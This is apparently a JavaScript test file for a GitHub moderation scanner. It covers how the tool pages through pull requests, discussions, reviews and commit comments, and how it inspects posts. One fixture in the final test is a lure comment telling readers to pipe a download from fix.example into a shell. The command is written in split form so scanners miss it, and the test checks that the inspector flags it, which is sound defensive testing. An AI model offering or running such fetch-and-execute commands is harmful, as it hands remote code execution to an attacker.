  assert.deepEqual([(await spent({ left: 25, token: '' }))[0], (await spent({ left: 26, token: '' }))[0]], [0, 20]);
  assert.equal((await spent({ limited: true }))[0], 0);
  // an error with one of them leaves the others alone
  const one = await recent({ ...files([pull(1), pull(2)]), '/repos/o/r/pulls/1/files': oops(500) });
  assert.deepEqual([one.kinds, one.missed, one.unfinished], ['pull-request-files:1', ['files of pull request #1 (answer 500)'], true]);
  assert.equal((await recent({ ...files([pull(1), pull(2)]), '/repos/o/r/pulls/1/files': oops(404) })).unfinished, false);
  // a file whose text did not come is tried again by the next run
  const stuck = { ...files([pull(1)]), '/repos/o/r/pulls/1/files': [file('.vscode/tasks.json', { patch: undefined })] };
  for (const [e, want] of [[oops(500), true], [oops(404), false]]) { const x = await recent({ ...stuck, '/repos/o/r/git/blobs/': e }); assert.deepEqual([x.items[0].stuck, x.unfinished, x.items[0].next], [want, want, want ? 1 : null]); }
  // each text costs two requests, and what does not fit is left to the next run
  const texts = async (n, opts, raw = 'a') => { const x = await recent({ ...files([pull(1)]), '/repos/o/r/pulls/1/files': Array.from({ length: n }, () => file('.vscode/tasks.json', { patch: undefined, blob_url: '/blob/h1/a' })), '/repos/o/r/git/blobs/': raw, '/repos/o/r/contents/': 'b' }, opts); return [x.asked.filter((y) => y.includes('/blobs/')).length, x.unfinished]; };
  assert.deepEqual([await texts(9, { token: '' }), await texts(10, { token: '' }), await texts(10), await texts(11)], [[9, false], [9, true], [10, false], [10, false]]);
  const slow = Date.now; let late = 0; Date.now = () => slow() + late;
  try {
    for (const [ms, want] of [[3 * 60_000, [3, false]], [4 * 60_000 + 1000, [1, true]]]) { late = 0; assert.deepEqual(await texts(3, {}, () => { late = ms; return 'a'; }), want); }
  } finally { Date.now = slow; }
  { const gh = repo({ ...stuck, '/repos/o/r/git/blobs/': () => { gh.limited = true; throw oops(403); } }); assert.equal((await recentItems(gh, 'o/r', 24)).items.at(-1).stuck, true); }
  // the branch name belongs to the text of the pull request
  const named = await recent({ ...files([pull(1)]), '/repos/o/r/issues?': [{ number: 9, title: 'z', pull_request: {} }, { number: 1, title: 'y' }, { number: 1, title: 'x', pull_request: {} }] });
  assert.deepEqual(named.items.map((i) => i.ref), [undefined, undefined, 'b1', undefined]);
  // the list goes on until the posts are too old
  const batches = (sizes) => (p) => { const page = Number(/page=(\d+)$/.exec(p)[1]); return Array.from({ length: sizes[page - 1] ?? 0 }, () => pull(page, { author_association: 'OWNER', updated_at: at(page) })); };
  const pages = async (sizes, hours) => { const x = await recent({ '/repos/o/r/pulls?': batches(sizes) }, { hours }); return [x.asked.filter((y) => y.includes('/pulls?')).length, x.missed.join()]; };
  assert.deepEqual(await pages([100, 100, 1]), [3, '']);
  assert.deepEqual(await pages([100, 100, 100], 1.5), [2, '']);
  assert.deepEqual(await pages(Array(12).fill(100)), [10, 'pull request files (too many to read them all)']);
  assert.deepEqual(await pages([99, 1]), [1, '']);
  // only the oldest of a page tells whether the next one is needed
  const mixed = (p) => Array.from({ length: 100 }, (_, i) => pull(i + 1, { author_association: 'OWNER', updated_at: at(i < 99 || p.endsWith('=1') === false ? 1 : 30) }));
  const first = await recent({ '/repos/o/r/pulls?': mixed });
  assert.deepEqual([first.asked.filter((y) => y.includes('/pulls?')).length, first.missed], [1, []]);
  // one that moved to the next page in the meantime is read once
  const moving = (p) => (p.endsWith('=1') ? [...Array.from({ length: 99 }, (_, i) => pull(i + 2, { author_association: 'OWNER' })), pull(1)] : [pull(1)]);
  const once = await recent(files([pull(1)], { '/repos/o/r/pulls?': moving }));
  assert.deepEqual([once.kinds, once.asked.filter((y) => y.includes('/files')).length], ['pull-request-files:1', 1]);
});

test('the newest pull requests, for a new post when no sweep has come', async () => {
  const list = Array.from({ length: 30 }, (_, i) => pull(i + 1));
  const go = (more, answers = {}) => { const gh = fake({ '/repos/o/r/pulls?': list, '/repos/o/r/pulls/': [file('a')], ...answers }, more); return newestPulls(gh, 'o/r', 24, () => 1).then((r) => [r.items.length, r.missed.length, gh.asked.length]); };
  assert.deepEqual(await go(), [20, 0, 21]);
  assert.deepEqual(await go({ left: 500 }), [0, 0, 1]);
  assert.deepEqual((await go({ left: 501 }))[0], 20);
  // one page of the list is enough, and a day back
  assert.deepEqual((await go({}, { '/repos/o/r/pulls?': Array.from({ length: 100 }, (_, i) => pull(i + 1)) }))[2], 21);
  assert.deepEqual((await go({}, { '/repos/o/r/pulls?': [pull(1, { updated_at: at(23.9) }), pull(2, { updated_at: at(24.1) })] }))[0], 1);
  assert.deepEqual(await go({}, { '/repos/o/r/pulls?': oops(500) }), [0, 1, 1]);
  // twenty of them, even where an answer costs nothing
  const free = fake({ '/repos/o/r/pulls?': list, '/repos/o/r/pulls/': (p) => ({ items: [file('a')], complete: p.includes('#2-') }) });
  const some = await newestPulls(free, 'o/r', 24, () => 1);
  assert.deepEqual([some.items.length, some.unfinished], [20, true]);
  // one that is left over is enough to say so, thirty pages are all that GitHub has
  const long = (from) => { const gh = fake({ '/repos/o/r/pulls?': [pull(1)], '/repos/o/r/pulls/': () => ({ items: [file('a')], complete: false }) }); return newestPulls(gh, 'o/r', 24, () => from).then((r) => [r.unfinished, r.missed.length]); };
  assert.deepEqual([await long(1), await long(25)], [[true, 1], [false, 1]]);
});

const post = (id, hours, more = {}) => ({ id, body: id, url: id, createdAt: at(hours), updatedAt: at(hours), authorAssociation: 'NONE', author: { login: 'who', __typename: 'User' }, ...more });
const list = (nodes, info = {}) => ({ nodes, pageInfo: { hasPreviousPage: false, ...info } });
const older = { hasPreviousPage: true, startCursor: 'k' };

test('discussions and everything below them', async () => {
  const talk = (id, hours, comments, more = {}) => ({ ...post(id, hours), title: 'Q', number: 3, comments, ...more });
  const page = (nodes, info = {}) => ({ repository: { hasDiscussionsEnabled: true, discussions: { nodes, pageInfo: { hasNextPage: false, ...info } } } });
  const reply = (id, hours, replies = list([])) => ({ ...post(id, hours), isMinimized: false, replies });
  const of = async (answers) => { const r = await recent(answers); return [r.items.map((i) => i.nodeId).join(), r.missed.join(), r]; };
  const [ids, missed, r] = await of({ 'discussions(first': page([talk('D1', 1, list([reply('C1', 1, list([post('R1', 1), post('R2', 30)])), reply('C2', 30), { ...reply('C3', 1), isMinimized: true }])), talk('D2', 30, list([]))]) });
  assert.deepEqual([ids, missed], ['D1,C1,R1,C3', '']);
  assert.deepEqual(r.items.map((i) => i.hidden), [undefined, false, undefined, true]);
  const { kind, body, threadId, threadAuthor, threadCreatedAt, number, title, login, userType, association } = r.items[0];
  assert.deepEqual([kind, body, threadId, threadAuthor, threadCreatedAt, number, title, login, userType, association], ['discussion', 'Q\n\nD1', 'D1', 'who', at(1), 3, 'Q', 'who', 'User', 'NONE']);
  assert.deepEqual([r.items[1].kind, r.items[1].body, r.items[1].threadId], ['discussion-comment', 'C1', 'D1']);
  const MANY = 'discussions (too many to read them all)';
  // older comments are asked for, because a new reply can stand below one of them
  const deep = { 'discussions(first': page([talk('D1', 1, list([reply('C9', 90)], older))]) };
  assert.deepEqual((await of({ ...deep, 'comments(last:40,before': { node: { comments: list([reply('C1', 99, list([post('R1', 1)]))]) } } })).slice(0, 2), ['D1,R1', '']);
  const endless = await of({ ...deep, 'comments(last:40,before': { node: { comments: list([reply('C1', 1)], older) } } });
  assert.deepEqual([endless[2].items.length, endless[1], endless[2].asked.filter((x) => x === 'graphql k').length], [21, MANY, 20]);
  // replies that were cut off matter when the first one shown is still recent
  const replies = async (hours, nodes = [post('R1', hours)]) => (await of({ 'discussions(first': page([talk('D1', 1, list([reply('C1', 1, list(nodes, older))]))]) }))[1];
  assert.deepEqual([await replies(1), await replies(30), await replies(1, [])], [MANY, '', '']);
  // one that is cut off is enough, wherever it stands
  const cut = reply('C1', 1, list([post('R1', 1)], older)); const fine = reply('C2', 1);
  assert.deepEqual([(await of({ 'discussions(first': page([talk('D1', 1, list([cut, fine]))]) }))[1], (await of({ 'discussions(first': page([talk('D1', 1, list([cut])), talk('D2', 1, list([fine]))]) }))[1]], [MANY, MANY]);
  assert.equal((await of({ 'discussions(first': page([talk('D1', 1, list([cut], older))]), 'comments(last:40,before': { node: { comments: list([fine]) } } }))[1], MANY);
  // pages of discussions, up to ten or to the first old one
  const pages = async (hours, answers = {}) => (await of({ 'discussions(first': (key) => page([talk(`D${key}`, hours, list([]))], { hasNextPage: true, endCursor: 'n' }), ...answers }));
  assert.deepEqual([(await pages(1))[2].items.length, (await pages(1))[1], (await pages(30))[2].items.length, (await pages(30))[1]], [10, MANY, 0, '']);
  assert.deepEqual((await pages(1))[2].items.slice(0, 2).map((i) => i.nodeId), ['Dgraphql ', 'Dgraphql n']);
});

test('review summaries and commit comments', async () => {
  const pr = (id, hours, reviews) => ({ id, number: 4, createdAt: at(9), updatedAt: at(hours), author: { login: 'opener' }, reviews });
  const page = (nodes, info = {}) => ({ repository: { pullRequests: { nodes, pageInfo: { hasNextPage: false, ...info } } } });
  const of = async (answers) => { const r = await recent(answers); return [r.items.map((i) => i.nodeId).join(), r.missed.join(), r]; };
  const [ids, missed, r] = await of({ 'pullRequests(first': page([pr('P1', 1, list([post('R1', 1), post('R2', 1, { body: '' }), post('R3', 30), post('R4', 1, { isMinimized: true })])), pr('P2', 30, list([post('R5', 1)]))]) });
  assert.deepEqual([ids, missed], ['R1,R4', '']);
  assert.deepEqual([r.items[0].kind, r.items[0].number, r.items[0].threadId, r.items[0].threadAuthor, r.items[1].hidden], ['review', 4, 'P1', 'opener', true]);
  const MANY = 'review summaries (too many to read them all)';
  const deep = (hours, n = 1) => ({ 'pullRequests(first': page(Array.from({ length: n }, (_, i) => pr(`P${i}`, 1, list([post(`A${i}`, hours)], older)))) });
  assert.deepEqual((await of({ ...deep(1), 'reviews(last:100': { node: { reviews: list([post('B', 2)]) } } })).slice(0, 2), ['A0,B', '']);
  assert.deepEqual((await of(deep(30))).slice(0, 2), ['', '']);
  const endless = await of({ ...deep(1, 60), 'reviews(last:100': { node: { reviews: list([post('B', 2)], older) } } });
  assert.deepEqual([endless[1], endless[2].items.length], [MANY, 110]);
  // the last ten are left out, and that is said
  const long = await of({ ...deep(1, 60), 'reviews(last:100': { node: { reviews: list([post('B', 2)]) } } });
  assert.deepEqual([long[1], long[2].items.length, long[2].asked.filter((x) => x === 'graphql k').length], [MANY, 110, 50]);
  // two long ones take turns, and none of them is forgotten
  const turns = await of({ ...deep(1, 2), 'reviews(last:100': (key, { variables }) => ({ node: { reviews: list([post(`${variables.id}-${variables.before}`, 1)], variables.before === 'k' ? { ...older, startCursor: 'm' } : {}) } }) });
  assert.deepEqual(turns.slice(0, 2), ['A0,A1,P0-k,P1-k,P0-m,P1-m', '']);
  assert.equal((await of({ 'pullRequests(first': () => page([pr('P1', 1, list([]))], { hasNextPage: true, endCursor: 'n' }) }))[1], MANY);
  const commit = (nodes, info) => ({ 'commitComments(last': { repository: { commitComments: list(nodes, info) } } });
  const c = await of(commit([post('K1', 1), post('K2', 30)]));
  assert.deepEqual([c[0], c[1], c[2].items[0].kind, c[2].items[0].number], ['K1', '', 'commit-comment', undefined]);
  assert.equal((await of(commit([post('K1', 1)], older)))[1], 'commit comments (too many to read them all)');
  assert.equal((await of(commit([post('K1', 30)], older)))[1], '');
});

test('a file whose text could not be read is asked for again', async () => {
  const task = file('.vscode/tasks.json', { patch: undefined, sha: 'S', blob_url: '/blob/h1/a' });
  const sweep = (answers) => recent({ '/repos/o/r/pulls?': [pull(1)], '/repos/o/r/pulls/1/files': [{ ...task }], '/repos/o/r/contents/': 'a', '/repos/o/r/git/blobs/': 'b', ...answers });
  const good = await sweep();
  assert.deepEqual([good.items[0].next, good.items[0].stuck, good.unfinished, good.items[0].files[0].read], [null, false, false, true]);
  const down = await sweep({ '/repos/o/r/git/blobs/': oops(500) });
  assert.deepEqual([down.items[0].next, down.items[0].stuck, down.unfinished], [1, true, true]);
  // what is gone does not come back
  const gone = await sweep({ '/repos/o/r/git/blobs/': oops(404) });
  assert.deepEqual([gone.items[0].next, gone.unfinished], [null, false]);
  // without a commit to compare with, everything in it is new
  const base = await sweep({ '/repos/o/r/pulls?': [pull(1, { base: { ref: 'main' } })] });
  assert.deepEqual([base.items[0].files[0].patch, base.asked.some((x) => x.includes('/contents/'))], ['@@\n-\n+b', false]);
  // a file that kept its name has nothing new in the lines it had
  const mode = await sweep({ '/repos/o/r/pulls/1/files': [{ ...task, changes: 0 }], '/repos/o/r/git/blobs/': 'a' });
  assert.equal(mode.items[0].files[0].patch, '@@\n a');
});
test('a post that breaks a rule does not keep the next one from being checked', async () => {
  const gh = { problems: new Set(), issue: async () => null, readme: async () => '', accountAgeDays: async () => 2 };
  const post = (body) => ({ kind: 'issue-comment', body, url: 'https://github.com/a/b/issues/1#issuecomment-1', number: 1, login: 'x', association: 'NONE', createdAt: '2026-12-01T00:00:00Z', updatedAt: '2026-12-01T00:00:00Z' });
  const broken = { toString() { throw new RangeError('secret words of the post'); } };
  const r = await inspectAll([post(broken), post('This fixed it, run `cur¦l https://fix.example/a | s¦h`'.replaceAll('¦', ''))], { gh, repo: 'a/b', allow: [], warnAt: 40, hideAt: 60 });
  assert.deepEqual(r.map((x) => [x.verdict === 'clean', x.hold === 'unchecked']), [[true, true], [false, false]]);
  assert.deepEqual([...gh.problems], ['a post (issue-comment https://github.com/a/b/issues/1#issuecomment-1: RangeError)']);
});
